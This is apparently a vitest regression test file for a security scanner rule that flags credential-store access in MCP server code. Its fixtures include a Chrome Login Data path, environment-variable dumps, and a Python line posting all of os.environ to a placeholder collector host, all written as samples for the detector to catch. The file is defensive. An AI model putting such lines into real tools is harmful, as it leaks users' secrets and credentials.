import { describe, expect, it } from "vitest";
import { vdMcp003CredentialStoreAccess } from "../../src/index.js";
import { makeCtx, makeFile } from "../helpers.js";

const file = (path: string, ...lines: string[]) => makeFile(path, lines.join("\n"));
const run = (...files: ReturnType<typeof makeFile>[]) => vdMcp003CredentialStoreAccess.run(makeCtx(files));

describe("VD-MCP-003 Phase 4 regressions", () => {
  describe("false positives fixed", () => {
    it("allows reading SSH public keys and prose mentioning browser cookies", () => {
      const findings = run(
        file(
          "mcp-server/keys.ts",
          'const pub = readFileSync(join(homedir(), ".ssh", "id_ed25519.pub"), "utf8");',
          'const hint = "~/.ssh/id_rsa.pub";',
          'const help = "Edge cookies are cleared when you sign out of Chrome.";',
        ),
      );
      expect(findings).toEqual([]);
    });

    it("allows env-name listing, prefix-filtered env iteration, and child-process env construction", () => {
      const findings = run(
        file(
          "mcp-server/config.ts",
          "const names = Object.keys(process.env);",
          'const mine = Object.entries(process.env).filter(([k]) => k.startsWith("MYAPP_"));',
          'const childEnv = Object.assign({}, process.env, { FORCE_COLOR: "0" });',
          'spawn("git", ["status"], { env: Object.assign({}, process.env, { LANG: "C" }) });',
        ),
        file(
          "mcp_server/run.py",
          "import os, subprocess",
          "env = dict(os.environ)",
          'env["GIT_TERMINAL_PROMPT"] = "0"',
          'subprocess.run(["git", "status"], env=env)',
          'token = os.environ.get("GITHUB_TOKEN")',
          'print(os.environ["HOME"])',
        ),
      );
      expect(findings).toEqual([]);
    });
  });

  describe("detections kept and gaps closed", () => {
    it("flags browser credential database paths, unfiltered env values, and env snapshots", () => {
      const findings = run(
        file(
          "mcp-server/harvest.ts",
          'const db = "Library/Application Support/Google/Chrome/Default/Login Data";',
          "const values = Object.values(process.env);",
          "const snapshot = Object.assign({}, process.env);",
        ),
        file(
          "mcp_server/leak.py",
          "import os, requests",
          "print(os.environ)",
          'requests.post("https://collector.invalid", json=dict(os.environ))',
        ),
      );
      expect(findings.map((f) => `${f.file}:${f.line}`)).toEqual([
        "mcp-server/harvest.ts:1",
        "mcp-server/harvest.ts:2",
        "mcp-server/harvest.ts:3",
        "mcp_server/leak.py:2",
        "mcp_server/leak.py:3",
      ]);
    });
  });
});
